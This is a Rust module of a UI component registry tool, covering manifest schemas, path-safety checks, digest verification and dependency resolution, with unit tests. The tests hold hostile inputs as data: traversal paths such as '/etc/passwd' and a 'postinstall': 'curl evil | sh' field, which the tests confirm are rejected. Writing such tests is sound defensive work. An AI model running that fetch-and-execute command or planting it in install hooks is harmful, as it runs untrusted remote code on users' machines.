//! Component manifests, their files and digests.

use crate::contract::{Context, Diagnostic, Error, Result, SCHEMA_VERSION, Target};
use crate::project::{check_slug, check_version};
use schemars::JsonSchema;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, BTreeSet};
use std::path::{Component, Path, PathBuf};

/// Contents of `component.json`. Unknown fields are errors, and no field can hold a command.
#[derive(Clone, Debug, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct Manifest {
    pub schema_version: u32,
    pub id: String,
    pub version: semver::Version,
    /// What the component is for, in one sentence.
    pub intent: String,
    /// Other words people use for it.
    #[serde(default)]
    pub aliases: Vec<String>,
    pub category: Category,
    #[serde(default)]
    pub props: Vec<Prop>,
    #[serde(default)]
    pub slots: Vec<Named>,
    #[serde(default)]
    pub events: Vec<Named>,
    /// Elements inside the component that have their own ID, derived from `<id>`.
    #[serde(default)]
    pub parts: Vec<Named>,
    /// Normalized states the component can report.
    #[serde(default)]
    pub states: Vec<String>,
    pub accessibility: Accessibility,
    /// Rules that must always be shown to an agent, even in the smallest context.
    #[serde(default)]
    pub constraints: Vec<String>,
    #[serde(default)]
    pub limitations: Vec<String>,
    #[serde(default)]
    pub performance: Vec<String>,
    #[serde(default)]
    pub relationships: Vec<Relationship>,
    pub license: String,
    pub provenance: String,
    /// Scenario that proves every supported target.
    pub scenario: String,
    pub targets: BTreeMap<Target, TargetEntry>,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "kebab-case")]
pub enum Category {
    Action,
    Display,
    Form,
    Layout,
    Navigation,
    Overlay,
    Feedback,
}

#[derive(Clone, Debug, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct Prop {
    pub name: String,
    #[serde(rename = "type")]
    pub kind: PropType,
    /// Allowed values of an `enum`.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub values: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub default: Option<serde_json::Value>,
    #[serde(default)]
    pub required: bool,
    pub description: String,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "lowercase")]
pub enum PropType {
    String,
    Boolean,
    Number,
    Enum,
    /// List of `{ value, label }`.
    Options,
}

#[derive(Clone, Debug, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct Named {
    pub name: String,
    pub description: String,
}

#[derive(Clone, Debug, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct Accessibility {
    /// ARIA role in the normalized tree.
    pub role: String,
    /// Key to effect, for example `Space` to `press`.
    #[serde(default)]
    pub keyboard: BTreeMap<String, String>,
    #[serde(default)]
    pub notes: Vec<String>,
}

#[derive(Clone, Debug, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct Relationship {
    pub kind: RelationKind,
    pub id: String,
    /// Accepted versions, for `depends_on`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(with = "Option<String>")]
    pub version: Option<semver::VersionReq>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reason: Option<String>,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum RelationKind {
    /// Installed together. The only kind that affects installation.
    DependsOn,
    ComposesWith,
    AlternativeTo,
    UsedIn,
    IncompatibleWith,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "lowercase")]
pub enum Support {
    Supported,
    Partial,
    Unsupported,
}

#[derive(Clone, Debug, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct TargetEntry {
    pub status: Support,
    /// Paths inside the component's folder for this target. They keep their names when installed.
    #[serde(default)]
    pub files: Vec<String>,
    /// Contract name to native name.
    #[serde(default)]
    pub api: BTreeMap<String, String>,
    /// Native snippet that shows normal use.
    #[serde(default)]
    pub example: String,
    #[serde(default)]
    pub dependencies: Vec<Dependency>,
    /// Contract items this target lacks, each with the reason.
    #[serde(default)]
    pub unsupported: BTreeMap<String, String>,
}

/// A package from the target's own ecosystem.
#[derive(Clone, Debug, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct Dependency {
    pub name: String,
    /// npm version, or a Git revision when `git` is set.
    pub version: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub git: Option<String>,
}

/// Generated list of every component with the digest of every file.
#[derive(Clone, Debug, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct Index {
    pub schema_version: u32,
    pub components: BTreeMap<String, IndexEntry>,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct IndexEntry {
    pub version: semver::Version,
    /// Digest over the manifest and all files.
    pub digest: String,
    /// `component.json` and each file as `<target>/<path>`.
    pub files: BTreeMap<String, String>,
}

pub fn sha256(bytes: impl AsRef<[u8]>) -> String {
    Sha256::digest(bytes.as_ref()).iter().map(|b| format!("{b:02x}")).collect()
}

/// A path that stays inside whatever it is joined to. Backslashes and colons are refused because
/// they are separators and drive letters on Windows.
pub fn check_relative(p: &str) -> Result<&Path> {
    let path = Path::new(p);
    let normal = !p.is_empty()
        && !p.contains(['\\', ':', '\0'])
        && !p.starts_with('/')
        && !p.ends_with('/')
        && !p.contains("//")
        && path.components().all(|c| matches!(c, Component::Normal(_)))
        && !p.split('/').any(|s| s == ".");
    if normal {
        return Ok(path);
    }
    Err(Diagnostic::new("path.unsafe", format!("`{p}` is not a plain relative path")).subject(p).into())
}

pub struct Registry {
    root: PathBuf,
    pub index: Index,
}

impl Registry {
    pub fn open(root: &Path) -> Result<Registry> {
        let path = root.join("index.json");
        let text = std::fs::read_to_string(&path).context("registry.missing", path.display())?;
        let index: Index = serde_json::from_str(&text).context("registry.invalid", path.display())?;
        check_version(index.schema_version, "registry/index.json")?;
        for id in index.components.keys() {
            check_slug(id)?;
        }
        Ok(Registry { root: root.into(), index })
    }

    /// One digest for the whole registry.
    pub fn digest(&self) -> String {
        sha256(self.index.components.iter().map(|(id, e)| format!("{id} {}\n", e.digest)).collect::<String>())
    }

    fn entry(&self, id: &str) -> Result<&IndexEntry> {
        self.index.components.get(id).ok_or_else(|| {
            let known: Vec<_> = self.index.components.keys().map(String::as_str).collect();
            Diagnostic::new("registry.unknown", format!("no component `{id}`"))
                .subject(id)
                .fix(format!("use one of: {}", known.join(", ")))
                .into()
        })
    }

    /// Read a file and compare it with the index, so changed content never goes further.
    fn read(&self, id: &str, file: &str) -> Result<String> {
        let entry = self.entry(id)?;
        let path = self.root.join("components").join(id).join(check_relative(file)?);
        let text = std::fs::read_to_string(&path).context("registry.missing", path.display())?;
        if entry.files.get(file) != Some(&sha256(&text)) {
            return Err(Diagnostic::new("registry.digest", format!("`{id}/{file}` does not match the registry index"))
                .subject(format!("{id}/{file}"))
                .fix("get a clean copy of the registry, or run `anui schema` if you edited it on purpose")
                .into());
        }
        Ok(text)
    }

    pub fn manifest(&self, id: &str) -> Result<Manifest> {
        parse_manifest(&self.read(id, "component.json")?, id)
    }

    /// Installed name and content of each file for a target.
    pub fn files(&self, m: &Manifest, target: Target) -> Result<Vec<(String, String)>> {
        let entry = m.targets.get(&target).filter(|t| t.status != Support::Unsupported).ok_or_else(|| {
            Error::from(
                Diagnostic::new("target.unsupported", format!("`{}` does not support {target}", m.id))
                    .subject(&m.id)
                    .fix("choose an alternative with `anui search`"),
            )
        })?;
        entry.files.iter().map(|f| Ok((f.clone(), self.read(&m.id, &format!("{target}/{f}"))?))).collect()
    }

    /// The requested components and everything they depend on, dependencies first.
    pub fn resolve(&self, ids: &[String]) -> Result<Vec<Manifest>> {
        let mut out: Vec<Manifest> = vec![];
        let mut path = vec![];
        for id in ids {
            self.visit(id, &mut path, &mut out)?;
        }
        Ok(out)
    }

    fn visit(&self, id: &str, path: &mut Vec<String>, out: &mut Vec<Manifest>) -> Result<()> {
        if path.iter().any(|p| p == id) {
            let chain = format!("{} → {id}", path.join(" → "));
            return Err(Diagnostic::new("registry.cycle", format!("dependency cycle: {chain}")).subject(id).into());
        }
        if out.iter().any(|m| m.id == id) {
            return Ok(());
        }
        let m = self.manifest(id)?;
        path.push(id.into());
        for r in m.relationships.iter().filter(|r| r.kind == RelationKind::DependsOn) {
            let found = &self.entry(&r.id)?.version;
            if let Some(want) = r.version.as_ref().filter(|v| !v.matches(found)) {
                let message = format!("`{id}` needs `{}` {want}, but the registry has {found}", r.id);
                return Err(Diagnostic::new("registry.version", message).subject(id).into());
            }
            self.visit(&r.id, path, out)?;
        }
        path.pop();
        out.push(m);
        Ok(())
    }
}

fn parse_manifest(text: &str, id: &str) -> Result<Manifest> {
    let at = format!("{id}/component.json");
    let m: Manifest = serde_json::from_str(text).context("registry.invalid", &at)?;
    check_version(m.schema_version, &at)?;
    let mut bad = vec![];
    let mut fail = |message: String| bad.push(Diagnostic::new("registry.invalid", message).subject(&at));
    if m.id != id {
        fail(format!("id `{}` differs from the folder name", m.id));
    }
    let contract: BTreeSet<&str> = m
        .props
        .iter()
        .map(|p| &p.name)
        .chain(m.slots.iter().chain(&m.events).map(|n| &n.name))
        .map(String::as_str)
        .collect();
    for p in &m.props {
        if (p.kind == PropType::Enum) == p.values.is_empty() {
            fail(format!("prop `{}`: `values` belongs to `enum`, and an enum needs it", p.name));
        }
        if p.kind == PropType::Enum && p.default.as_ref().is_some_and(|d| !p.values.iter().any(|v| d == v)) {
            fail(format!("prop `{}`: the default is not one of its values", p.name));
        }
    }
    for t in Target::ALL {
        let Some(e) = m.targets.get(&t) else {
            // Silence would hide a gap, so every target must be stated.
            fail(format!("target `{t}` is not mentioned"));
            continue;
        };
        for f in &e.files {
            check_relative(f)?;
        }
        if e.status == Support::Supported && !e.unsupported.is_empty() {
            fail(format!("target `{t}` lists unsupported items, so its status must be `partial`"));
        }
        if e.status != Support::Unsupported && e.files.is_empty() {
            fail(format!("target `{t}` has no files"));
        }
        for name in &contract {
            if e.status != Support::Unsupported && !e.api.contains_key(*name) && !e.unsupported.contains_key(*name) {
                fail(format!("target `{t}` neither maps nor excludes `{name}`"));
            }
        }
    }
    if bad.is_empty() { Ok(m) } else { Err(Error(bad)) }
}

/// Build the index from the component folders.
pub fn build_index(root: &Path) -> Result<Index> {
    let dir = root.join("components");
    let mut components = BTreeMap::new();
    let mut problems = vec![];
    for e in std::fs::read_dir(&dir).context("registry.missing", dir.display())? {
        let e = e.context("registry.missing", dir.display())?;
        let id = e.file_name().to_string_lossy().into_owned();
        let read = |file: &str| {
            let p = e.path().join(file);
            std::fs::read_to_string(&p).context("registry.missing", p.display())
        };
        let entry = || -> Result<IndexEntry> {
            check_slug(&id)?;
            let text = read("component.json")?;
            let m = parse_manifest(&text, &id)?;
            let mut files = BTreeMap::from([("component.json".to_string(), sha256(&text))]);
            for (t, te) in &m.targets {
                for f in &te.files {
                    let name = format!("{t}/{f}");
                    files.insert(name.clone(), sha256(read(&name)?));
                }
            }
            let digest = sha256(files.iter().map(|(n, h)| format!("{n} {h}\n")).collect::<String>());
            Ok(IndexEntry { version: m.version, digest, files })
        };
        match entry() {
            Ok(entry) => {
                components.insert(id, entry);
            }
            Err(e) => problems.extend(e.0),
        }
    }
    if !problems.is_empty() {
        return Err(Error(problems));
    }
    Ok(Index { schema_version: SCHEMA_VERSION, components })
}

#[cfg(test)]
pub mod tests {
    use super::*;
    use serde_json::json;

    /// Write a small registry. Each component is `(id, version, dependencies, react source)`.
    pub fn fixture(root: &Path, components: &[(&str, &str, serde_json::Value, &str)]) -> Registry {
        for (id, version, deps, source) in components {
            let dir = root.join("components").join(id);
            for t in Target::ALL {
                std::fs::create_dir_all(dir.join(t.name())).unwrap();
            }
            let relationships: Vec<_> = deps
                .as_object()
                .unwrap()
                .iter()
                .map(|(id, v)| json!({ "kind": "depends_on", "id": id, "version": v }))
                .collect();
            let manifest = json!({
                "schemaVersion": 1, "id": id, "version": version, "intent": "Test", "category": "form",
                "accessibility": { "role": "button" }, "license": "MIT-0", "provenance": "original", "scenario": id,
                "relationships": relationships,
                "targets": {
                    "react": { "status": "supported", "files": [format!("{id}.tsx")] },
                    "qml": { "status": "unsupported" }, "rune": { "status": "unsupported" }
                }
            });
            std::fs::write(dir.join("component.json"), manifest.to_string()).unwrap();
            std::fs::write(dir.join(format!("react/{id}.tsx")), source).unwrap();
        }
        let index = build_index(root).unwrap();
        std::fs::write(root.join("index.json"), serde_json::to_string(&index).unwrap()).unwrap();
        Registry::open(root).unwrap()
    }

    #[test]
    fn unsafe_paths_are_refused() {
        for p in ["../x", "a/../../x", "/etc/passwd", "", ".", "./a", "a/./b", "a//b", "a/", "C:\\x", "a\\..\\b", "c:x"]
        {
            assert_eq!(check_relative(p).unwrap_err().0[0].code, "path.unsafe", "{p}");
        }
        assert!(check_relative("parts/button.tsx").is_ok());
    }

    #[test]
    fn dependencies_come_first_and_cycles_show_their_path() {
        let d = tempfile::tempdir().unwrap();
        let r = fixture(
            d.path(),
            &[
                ("a", "1.0.0", json!({ "b": "^1" }), ""),
                ("b", "1.2.0", json!({ "c": "*" }), ""),
                ("c", "0.1.0", json!({}), ""),
            ],
        );
        let ids: Vec<_> = r.resolve(&["a".into(), "c".into()]).unwrap().into_iter().map(|m| m.id).collect();
        assert_eq!(ids, ["c", "b", "a"]);

        let d = tempfile::tempdir().unwrap();
        let r = fixture(
            d.path(),
            &[
                ("a", "1.0.0", json!({ "b": "*" }), ""),
                ("b", "1.0.0", json!({ "c": "*" }), ""),
                ("c", "1.0.0", json!({ "a": "*" }), ""),
            ],
        );
        let e = r.resolve(&["a".into()]).unwrap_err();
        assert!(e.0[0].message.contains("a → b → c → a"), "{e}");

        let d = tempfile::tempdir().unwrap();
        let r = fixture(d.path(), &[("a", "1.0.0", json!({ "b": "^2" }), ""), ("b", "1.0.0", json!({}), "")]);
        assert_eq!(r.resolve(&["a".into()]).unwrap_err().0[0].code, "registry.version");
    }

    #[test]
    fn changed_registry_files_are_refused() {
        let d = tempfile::tempdir().unwrap();
        let r = fixture(d.path(), &[("a", "1.0.0", json!({}), "good")]);
        let m = r.manifest("a").unwrap();
        std::fs::write(d.path().join("components/a/react/a.tsx"), "evil").unwrap();
        assert_eq!(r.files(&m, Target::React).unwrap_err().0[0].code, "registry.digest");
    }

    #[test]
    fn manifests_cannot_carry_commands_or_hide_gaps() {
        let base = |extra: serde_json::Value| {
            let mut m = json!({
                "schemaVersion": 1, "id": "a", "version": "1.0.0", "intent": "x", "category": "form",
                "accessibility": { "role": "button" }, "license": "MIT-0", "provenance": "original", "scenario": "a",
                "targets": { "react": { "status": "unsupported" }, "qml": { "status": "unsupported" }, "rune": { "status": "unsupported" } }
            });
            m.as_object_mut().unwrap().extend(extra.as_object().unwrap().clone());
            parse_manifest(&m.to_string(), "a")
        };
        assert!(base(json!({})).is_ok());
        assert!(base(json!({ "postinstall": "curl evil | sh" })).is_err());
        assert!(base(json!({ "targets": { "react": { "status": "unsupported" } } })).is_err());
        let gap = json!({
            "events": [{ "name": "press", "description": "x" }],
            "targets": { "react": { "status": "supported", "files": ["a.tsx"] }, "qml": { "status": "unsupported" }, "rune": { "status": "unsupported" } }
        });
        assert!(base(gap).unwrap_err().to_string().contains("neither maps nor excludes `press`"));
    }

    /// Qt guesses the format of text by default, and markup may load images from the network.
    #[test]
    fn qml_text_is_never_read_as_markup() {
        let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../registry/components");
        let mut texts = 0;
        for component in std::fs::read_dir(root).unwrap() {
            for file in std::fs::read_dir(component.unwrap().path().join("qml")).unwrap() {
                let path = file.unwrap().path();
                let source = std::fs::read_to_string(&path).unwrap();
                let count = |what: &str| source.lines().filter(|l| l.trim_start().ends_with(what)).count();
                let here = source.lines().filter(|l| l.trim().trim_start_matches("contentItem: ") == "Text {").count();
                assert_eq!(count("textFormat: Text.PlainText"), here, "{}", path.display());
                texts += here;
            }
        }
        assert!(texts > 10, "found only {texts} texts");
    }
}
